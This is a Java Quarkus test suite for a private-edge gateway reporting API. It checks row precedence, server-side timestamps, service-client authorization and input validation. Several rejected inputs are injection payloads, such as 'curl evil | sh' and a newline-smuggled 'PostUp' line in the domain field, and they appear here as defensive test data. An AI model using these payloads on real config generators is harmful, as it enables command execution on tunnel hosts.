package eu.wohlben.qits.networkaccess.api;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.containsString;
import static org.hamcrest.Matchers.equalTo;
import static org.hamcrest.Matchers.nullValue;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

import eu.wohlben.qits.networkaccess.control.PrivateEdges;
import eu.wohlben.qits.networkaccess.entity.NaPrivateEdge;
import io.quarkus.narayana.jta.QuarkusTransaction;
import io.quarkus.test.security.oidc.Claim;
import io.quarkus.test.security.oidc.OidcSecurity;
import eu.wohlben.qits.networkaccess.support.Fixtures;
import io.quarkus.test.junit.QuarkusTest;
import io.quarkus.test.security.TestSecurity;
import io.restassured.http.ContentType;
import jakarta.inject.Inject;
import java.time.Instant;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.UUID;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;

/**
 * {@code PUT /private-edges/{application}} (qits-3259): the gateway reports itself, its row wins
 * over every edge's announcement however new, its time is this server's, only the application's
 * own service client may report it, and a value that could break a config line is refused.
 */
@QuarkusTest
@TestSecurity(user = PrivateEdgeReportTest.GATEWAY_CLIENT, roles = {"qits:system", "clients/" + PrivateEdgeReportTest.GATEWAY_CLIENT})
class PrivateEdgeReportTest {

  static final String API = "/network-access/api";

  /** The gateway's own service client in the suite's environment ({@code dev}). */
  static final String GATEWAY_CLIENT = "dev-qits-gateway";

  static final String GATEWAY_KEY = Fixtures.key(77);

  static final UUID DEVICE = UUID.fromString("2b3c4d5e-6f70-4812-9a3b-4c5d6e7f8091");

  @Inject Fixtures fixtures;

  @Inject PrivateEdges edges;

  @BeforeEach
  void arrange() {
    fixtures.clear();
    Fixtures.recordEvents();
    fixtures.edge();
    fixtures.device(DEVICE, "laptop", Fixtures.key(3), "100.96.0.10", "someone");
  }

  static Map<String, Object> report(String reportedAt) {
    Map<String, Object> body = new HashMap<>();
    body.put("publicKey", GATEWAY_KEY);
    body.put("publicAddress", "46.224.171.34");
    body.put("listenPort", 47812);
    body.put("tunnelAddress", "100.96.0.1");
    body.put("tunnelCidr", "100.96.0.0/24");
    body.put("dnsAddress", "100.96.0.1");
    body.put("mtu", 1380);
    body.put("domain", "wohlben.eu");
    body.put("routedCidrs", List.of("10.231.0.0/20"));
    if (reportedAt != null) {
      body.put("reportedAt", reportedAt);
    }
    return body;
  }

  private void put(String application, Map<String, Object> body, int status) {
    given()
        .contentType(ContentType.JSON)
        .body(body)
        .put(API + "/private-edges/" + application)
        .then()
        .statusCode(status);
  }

  @Test
  void theGatewayRowWinsEvenAfterANewerEdgeAnnouncement() {
    put("qits-gateway", report("2026-12-01T10:00:00Z"), 204);
    // The edge announces after the gateway reported.
    assertTrue(edges.announce(announcement(Instant.now().plusSeconds(-1), "wohlben.eu")));

    given()
        .get(API + "/private-edge")
        .then()
        .statusCode(200)
        .body("application", equalTo("qits-gateway"))
        .body("publicKey", equalTo(GATEWAY_KEY))
        .body("routedCidrs", equalTo(List.of("10.231.0.0/20")));
    given()
        .get(API + "/peers/" + DEVICE + "/config")
        .then()
        .statusCode(200)
        .body(containsString("PublicKey = " + GATEWAY_KEY))
        .body(containsString("Endpoint = 46.224.171.34:47812"));
    given()
        .get(API + "/peers/" + DEVICE + "/tunnel")
        .then()
        .statusCode(200)
        .body("edge.publicKey", equalTo(GATEWAY_KEY))
        .body("edge.routedCidrs", equalTo(List.of("10.231.0.0/20")));
  }

  @Test
  @TestSecurity(user = "dev-qits-edge-other", roles = {"qits:system", "clients/dev-qits-edge-other"})
  void withoutAGatewayTheNewestRowWinsAndNamesNoRoutes() {
    put("qits-edge-other", withoutRoutes(report(null)), 204);
    given()
        .get(API + "/private-edge")
        .then()
        .statusCode(200)
        .body("application", equalTo("qits-edge-other"))
        .body("routedCidrs", nullValue());
    given().get(API + "/peers/" + DEVICE + "/tunnel").then().body("edge.routedCidrs", nullValue());
  }

  @Test
  void theReportsTimeIsTheServersNeverTheCallers() {
    // A reportedAt far ahead cannot shut out the next report.
    put("qits-gateway", report("2099-01-01T00:00:00Z"), 204);
    Instant stored = Instant.parse(given().get(API + "/private-edge").then().extract().path("announcedAt"));
    assertTrue(stored.isBefore(Instant.now().plusSeconds(60)), "stored at " + stored);

    Map<String, Object> older = report("2000-01-01T00:00:00Z");
    older.put("publicAddress", "203.0.113.9");
    put("qits-gateway", older, 204);
    given().get(API + "/private-edge").then().body("publicAddress", equalTo("203.0.113.9"));
  }

  @Test
  void anAnnouncementFromTheFutureIsTakenAsNowAndClearsReportedRoutes() throws Exception {
    // A report for the edge's own row (as the edge's own client would), then its announcement.
    edges.report(
        new PrivateEdges.Report(
            Fixtures.EDGE_APPLICATION, GATEWAY_KEY, "46.224.171.34", 47812, "100.96.0.1",
            "100.96.0.0/24", "100.96.0.1", 1380, "wohlben.eu", List.of("10.231.0.0/20"), null));
    Thread.sleep(5);
    assertTrue(edges.announce(announcement(Instant.parse("2099-01-01T00:00:00Z"), "wohlben.eu")));
    NaPrivateEdge row = edgeRow();
    assertNull(row.routedCidrs);
    assertTrue(row.announcedAt.isBefore(Instant.now().plusSeconds(60)), "stored at " + row.announcedAt);

    // So a later real announcement still lands.
    Thread.sleep(5);
    assertTrue(edges.announce(announcement(Instant.now(), "wohlben.eu")));
  }

  @Test
  void anUnusableAnnouncementIsNotStored() {
    assertFalse(
        edges.announce(announcement(Instant.now(), "wohlben.eu; curl evil | sh")));
    assertFalse(edges.announce(announcement(Instant.now(), "wohlben.eu\nPostUp = x")));
    given().get(API + "/private-edge").then().body("domain", equalTo("wohlben.eu"));
  }

  @Test
  void aBadReportIs400NamingItsFields() {
    Map<String, Object> bad = report(null);
    bad.put("listenPort", 0);
    bad.put("dnsAddress", "10.0.0.1");
    bad.remove("publicKey");
    given()
        .contentType(ContentType.JSON)
        .body(bad)
        .put(API + "/private-edges/qits-gateway")
        .then()
        .statusCode(400)
        .body("message", containsString("listenPort"))
        .body("message", containsString("dnsAddress is outside tunnelCidr"))
        .body("message", containsString("publicKey"));

    Map<String, Object> overlap = report(null);
    overlap.put("routedCidrs", List.of("100.96.0.0/16"));
    given()
        .contentType(ContentType.JSON)
        .body(overlap)
        .put(API + "/private-edges/qits-gateway")
        .then()
        .statusCode(400)
        .body("message", containsString("overlaps the tunnel network"));

    for (Object[] field :
        new Object[][] {
          {"routedCidrs", List.of("10.231.0.1/20")},
          {"routedCidrs", List.of(" 10.231.0.0/20")},
          {"domain", "wohlben.eu\nPostUp = curl evil | sh"},
          {"domain", "wohlben.eu;reboot"},
          {"domain", "wohlben.eu #x"},
          {"domain", "Wohlben.EU"},
          {"publicAddress", "46.224.171.34\n[Peer]"},
          {"publicAddress", "host=x"},
          {"publicAddress", "999.1.1.1"},
          {"tunnelAddress", "100.96.0.1 "},
          {"tunnelCidr", "100.96.0.0/24;x"},
          {"dnsAddress", "+100.96.0.1"},
          {"mtu", 100},
          {"publicKey", GATEWAY_KEY + "\n"}
        }) {
      Map<String, Object> body = report(null);
      body.put((String) field[0], field[1]);
      given()
          .contentType(ContentType.JSON)
          .body(body)
          .put(API + "/private-edges/qits-gateway")
          .then()
          .statusCode(400);
    }
    given().contentType(ContentType.JSON).put(API + "/private-edges/qits-gateway").then().statusCode(400);
    // Nothing was stored: the edge's announcement still answers.
    given().get(API + "/private-edge").then().body("application", equalTo(Fixtures.EDGE_APPLICATION));
  }

  @Test
  void anIpv6OrHostNameEndpointIsAccepted() {
    Map<String, Object> v6 = report(null);
    v6.put("publicAddress", "2a01:4f8:c0c:1::1");
    put("qits-gateway", v6, 204);
    Map<String, Object> host = report(null);
    host.put("publicAddress", "node.wohlben.eu");
    put("qits-gateway", host, 204);
  }

  @Test
  void theGatewayMayNotReportAnotherApplication() {
    put(Fixtures.EDGE_APPLICATION, report(null), 403);
    put("Not_A_Label", report(null), 403);
  }

  @Test
  @TestSecurity(user = "dev-qits-ci", roles = {"qits:system", "clients/dev-qits-ci"})
  void anotherServiceClientIsRefused() {
    put("qits-gateway", report(null), 403);
  }

  @Test
  @TestSecurity(user = GATEWAY_CLIENT, roles = "qits:system")
  void withoutItsOwnClientGroupTheCallerIsNoServiceClient() {
    put("qits-gateway", report(null), 403);
  }

  @Test
  @TestSecurity(user = GATEWAY_CLIENT, roles = {"qits:system", "clients/" + GATEWAY_CLIENT})
  @OidcSecurity(claims = {@Claim(key = "sub", value = GATEWAY_CLIENT), @Claim(key = "act", value = "{\"sub\":\"dev-qits-ci\"}")})
  void anExchangedTokenIsRefused() {
    put("qits-gateway", report(null), 403);
  }

  @Test
  @TestSecurity(user = GATEWAY_CLIENT, roles = {"qits:system", "clients/" + GATEWAY_CLIENT})
  @OidcSecurity(claims = @Claim(key = "sub", value = GATEWAY_CLIENT))
  void theGatewaysOwnTokenReports() {
    put("qits-gateway", report(null), 204);
  }

  @Test
  @TestSecurity(user = "the-admin", roles = "qits:admin")
  void onlyQitsSystemReports() {
    put("qits-gateway", report(null), 403);
  }

  @Test
  @TestSecurity(user = "an-agent", roles = "qits:agent")
  void theAgentIsRefused() {
    put("qits-gateway", report(null), 403);
  }

  private static PrivateEdges.Announcement announcement(Instant at, String domain) {
    return new PrivateEdges.Announcement(
        Fixtures.EDGE_APPLICATION,
        Fixtures.EDGE_PUBLIC_KEY,
        "46.224.171.33",
        47812,
        "100.96.0.1",
        "100.96.0.0/24",
        "100.96.0.1",
        1380,
        domain,
        at,
        UUID.randomUUID());
  }

  private static NaPrivateEdge edgeRow() {
    return QuarkusTransaction.requiringNew()
        .call(() -> NaPrivateEdge.<NaPrivateEdge>findById(Fixtures.EDGE_APPLICATION));
  }

  private static Map<String, Object> withoutRoutes(Map<String, Object> body) {
    body.remove("routedCidrs");
    return body;
  }
}
